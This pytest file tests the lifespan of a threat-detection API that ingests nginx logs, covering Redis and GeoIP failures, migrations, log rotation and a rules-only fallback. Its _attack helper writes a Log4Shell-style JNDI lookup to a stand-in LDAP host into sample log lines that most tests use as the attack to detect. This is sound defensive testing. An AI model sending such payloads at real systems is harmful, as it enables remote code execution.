"""
©AngelaMos | 2026
test_lifespan.py

Tests application startup and shutdown with the real lifespan,
on a SQLite file and without a usable Redis

Checks that the batch size, the ensemble weights, and the
queue sizes arrive in the pipeline, that the rules work alone
if the models are broken, that a Redis or an nginx log that
cannot be used
is reported by /ready while the API stays up, that a Redis that
does not answer holds up one request and not each of them,
that /health counts events which the database refuses,
that a new installation knows where its first attack came
from, and one that cannot download the GeoIP databases works
without, that an empty database can be queried after the first
start and an old one is migrated by it, that a second start
continues in the nginx log where the first one stopped, and
that shutdown ends every background task

Connects to:
  app/factory           - create_app, lifespan
  core/redis_manager    - connect, ping, RedisBreaker
  core/migrations       - upgrade_database
  core/ingestion/tailer - LogTailer
  core/enrichment/geoip - GeoIPService
  api/health            - /ready, /health
  api/ingest            - /ingest/batch
  api/threats           - /threats
"""

import asyncio
import json
import os
from collections.abc import AsyncIterator
from contextlib import asynccontextmanager
from pathlib import Path
from typing import Any

import pytest
from alembic import command
from alembic.config import Config
from alembic.script import ScriptDirectory
from fastapi import FastAPI
from httpx import ASGITransport, AsyncClient
from sqlalchemy import Connection, text
from sqlalchemy.ext.asyncio import create_async_engine

from app.config import settings
from app.core.ingestion import tailer as tailer_module
from app.core.migrations import ALEMBIC_INI, alembic_config
from app.factory import create_app
from tests.dbip_server import DbIpServer


POLL_SECONDS = 0.02
TIMEOUT_SECONDS = 30


@pytest.fixture
def log(monkeypatch: pytest.MonkeyPatch) -> Path:
    """
    The nginx log, empty and looked at more often than in production
    """
    monkeypatch.setattr(tailer_module, "POLL_INTERVAL_SECONDS", POLL_SECONDS)
    path = Path(settings.nginx_log_path)
    path.parent.mkdir()
    path.touch()
    return path


def _attack(path: str, ip: str = "203.0.113.7") -> str:
    """
    Log line of an attack that is stored without models and without Redis
    """
    return (
        f'{ip} - - [22/Dec/2026:15:00:00 +0000] "GET {path}?x='
        '${jndi:ldap://198.51.100.66/a} HTTP/1.1" 200 512 "-" "curl/8.11.1"\n'
    )


@asynccontextmanager
async def _running() -> AsyncIterator[tuple[FastAPI, AsyncClient]]:
    """
    The application from startup to shutdown, and a client for its API
    """
    app = create_app()
    async with (
            app.router.lifespan_context(app),
            AsyncClient(
                transport = ASGITransport(app = app),
                base_url = "http://localhost",
            ) as client,
    ):
        yield app, client


async def _stored_events(client: AsyncClient, count: int) -> list[dict[str, Any]]:
    """
    The stored events, once there are this many
    """
    events: list[dict[str, Any]] = []
    async with asyncio.timeout(TIMEOUT_SECONDS):
        while len(events) < count:
            await asyncio.sleep(POLL_SECONDS)
            events = (await client.get("/threats")).json()["items"]
    return events


async def _attacked_paths(client: AsyncClient, count: int) -> set[str]:
    """
    Paths of the stored events, once there are this many
    """
    return {event["request_path"] for event in await _stored_events(client, count)}


async def test_unusable_redis_is_reported(capsys: pytest.CaptureFixture[str]) -> None:
    """
    Startup names the reason, /ready says not ready, and /health still answers
    """
    async with _running() as (_, client):
        lines = [json.loads(line) for line in capsys.readouterr().out.splitlines()]
        ready = await client.get("/ready")
        health = await client.get("/health")
    errors = [line["message"] for line in lines if line["level"] == "ERROR"]

    assert len(errors) == 1
    assert "Redis" in errors[0]
    assert "127.0.0.1:1" in errors[0]
    assert ready.status_code == 503
    assert ready.json()["checks"]["redis"] == "error"
    assert ready.json()["checks"]["database"] == "ok"
    assert health.status_code == 200


async def test_silent_redis_costs_the_application_one_timeout(
    mute_redis: list[object],
) -> None:
    """
    Every attack is stored. After the check at startup, the first command that
    gets no answer is the last one for all parts of the application
    """
    lines = [_attack(f"/{i}") for i in range(20)]
    async with _running() as (_, client):
        await client.post("/ingest/batch", json = {"lines": lines})
        assert len(await _attacked_paths(client, len(lines))) == len(lines)

    assert len(mute_redis) == 2


async def test_health_counts_events_that_the_database_refuses() -> None:
    """
    No nginx logs such a status, but a program can send one to the API
    """
    refused = _attack("/refused").replace(" 200 ", f" {2**64} ")
    async with _running() as (_, client):
        lines = [refused, _attack("/stored")]
        await client.post("/ingest/batch", json = {"lines": lines})
        assert await _attacked_paths(client, 1) == {"/stored"}
        stats = (await client.get("/health")).json()["pipeline_stats"]

    assert stats["store_errors"] == 1


async def test_new_installation_locates_its_first_attack(
    dbip_server: DbIpServer,
) -> None:
    """
    Without an account or a setting, the API says where an attack came from,
    through whose network, and whom to credit for that
    """
    async with _running() as (_, client):
        line = _attack("/located", ip = "8.8.8.8")
        await client.post("/ingest/batch", json = {"lines": [line]})
        [event] = await _stored_events(client, 1)

    assert event["geo"] == {
        "country": "US",
        "country_name": "United States",
        "city": "Mountain View",
        "lat": 37.422,
        "lon": -122.085,
        "asn": 15169,
        "org": "Google LLC",
        "source": "DB-IP",
    }


async def test_start_without_locations_is_a_start(
    capsys: pytest.CaptureFixture[str],
) -> None:
    """
    While DB-IP cannot be reached, attacks are stored without a location, and
    the log says why
    """
    async with _running() as (_, client):
        line = _attack("/unlocated", ip = "8.8.8.8")
        await client.post("/ingest/batch", json = {"lines": [line]})
        [event] = await _stored_events(client, 1)
    lines = [json.loads(line) for line in capsys.readouterr().out.splitlines()]
    warnings = [line["message"] for line in lines if line["level"] == "WARNING"]

    assert {*event["geo"].values()} == {None}
    assert "No GeoIP city database yet — countries and cities are unknown" in warnings
    assert any("dbip-city-lite not downloaded: Connect" in text for text in warnings)


@pytest.mark.skipif(os.geteuid() == 0, reason = "root can read every file")
async def test_unreadable_log_leaves_the_api_up(log: Path) -> None:
    """
    Without permission for the log, lines can still be sent to the API, and
    /ready says what is missing until the permission is there
    """
    log.chmod(0)
    async with _running() as (_, client), asyncio.timeout(TIMEOUT_SECONDS):
        sent = await client.post("/ingest/batch", json = {"lines": [_attack("/sent")]})
        assert sent.json() == {"queued": 1}
        assert await _attacked_paths(client, 1) == {"/sent"}
        assert (await client.get("/ready")).json()["checks"]["log"] == "error"

        log.chmod(0o600)
        while (await client.get("/ready")).json()["checks"]["log"] != "ok":
            await asyncio.sleep(POLL_SECONDS)


async def test_shutdown_ends_every_task(log: Path) -> None:
    """
    Nothing the application started outlives it
    """
    before = asyncio.all_tasks()
    async with _running():
        assert len(asyncio.all_tasks()) > len(before)
    assert asyncio.all_tasks() == before


async def test_tuning_settings_reach_the_pipeline(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    BATCH_SIZE, the ensemble weights, and the size of each queue are the ones
    the pipeline uses
    """
    tuning = {
        "batch_size": 7,
        "ensemble_weight_ae": 0.2,
        "ensemble_weight_rf": 0.5,
        "ensemble_weight_if": 0.3,
        "raw_queue_size": 11,
        "parsed_queue_size": 12,
        "feature_queue_size": 13,
        "alert_queue_size": 14,
    }
    for name, value in tuning.items():
        monkeypatch.setattr(settings, name, value)

    async with _running() as (app, _):
        pipeline = app.state.pipeline

    assert pipeline._batch_size == 7
    assert pipeline._ensemble_weights == {"ae": 0.2, "rf": 0.5, "if": 0.3}
    assert pipeline.raw_queue.maxsize == 11
    assert pipeline._parsed_queue.maxsize == 12
    assert pipeline._feature_queue.maxsize == 13
    assert pipeline._alert_queue.maxsize == 14


async def test_broken_models_leave_the_rules_at_work(
    capsys: pytest.CaptureFixture[str],
) -> None:
    """
    A disk can fail, and a copy can break off. The log names the reason, the
    API says that no models are in use, and attacks are detected
    """
    models = Path(settings.model_dir)
    models.mkdir(parents = True)
    for name in ("ae.onnx", "rf.onnx", "if.onnx", "scaler.json", "threshold.json"):
        (models / name).write_bytes(b"not a model")

    async with _running() as (_, client):
        await client.post("/ingest/batch", json = {"lines": [_attack("/attacked")]})
        [event] = await _stored_events(client, 1)
        status = (await client.get("/models/status")).json()
        ready = (await client.get("/ready")).json()

    assert (event["severity"], event["model_version"]) == ("HIGH", None)
    assert (status["models_loaded"], status["detection_mode"]) == (False, "rules")
    assert ready["checks"]["models_loaded"] is False
    lines = [json.loads(line) for line in capsys.readouterr().out.splitlines()]
    errors = [line for line in lines if "Failed to load" in line["message"]]
    assert len(errors) == 1
    assert "traceback" in errors[0]


async def test_empty_database_can_be_queried_after_the_start() -> None:
    """
    The first start creates the tables, and the second one accepts them
    """
    for _ in range(2):
        async with _running() as (_, client):
            threats = await client.get("/threats")
            models = await client.get("/models/status")

        assert threats.json()["items"] == []
        assert models.json()["active_models"] == []


async def test_start_brings_an_old_database_up_to_date() -> None:
    """
    An installation in the first schema, with no revision recorded, gets the
    columns that storing an event needs
    """
    revisions = ScriptDirectory.from_config(Config(ALEMBIC_INI))

    def create_first_schema(connection: Connection) -> None:
        """
        Create the tables of the first revision, and drop the record of it
        """
        command.upgrade(alembic_config(connection), revisions.get_base())
        connection.execute(text("DROP TABLE alembic_version"))

    engine = create_async_engine(settings.database_url)
    async with engine.begin() as connection:
        await connection.run_sync(create_first_schema)

    async with _running() as (_, client):
        await client.post("/ingest/batch", json = {"lines": [_attack("/new")]})
        assert await _attacked_paths(client, 1) == {"/new"}

    async with engine.connect() as connection:
        recorded = await connection.scalar(
            text("SELECT version_num FROM alembic_version")
        )
    await engine.dispose()
    assert recorded == revisions.get_current_head()


async def test_attacks_logged_during_a_downtime_are_stored(log: Path) -> None:
    """
    A backend that is started again reads on where it stopped, in the rotated
    log first and then in the new one
    """
    async with _running():
        pass
    log.write_text(_attack("/before-the-rotation"))
    log.rename(log.with_name("access.log.1"))
    log.write_text(_attack("/after-the-rotation"))

    async with _running() as (_, client):
        assert await _attacked_paths(client,
                                     2) == {
                                         "/before-the-rotation",
                                         "/after-the-rotation",
                                     }
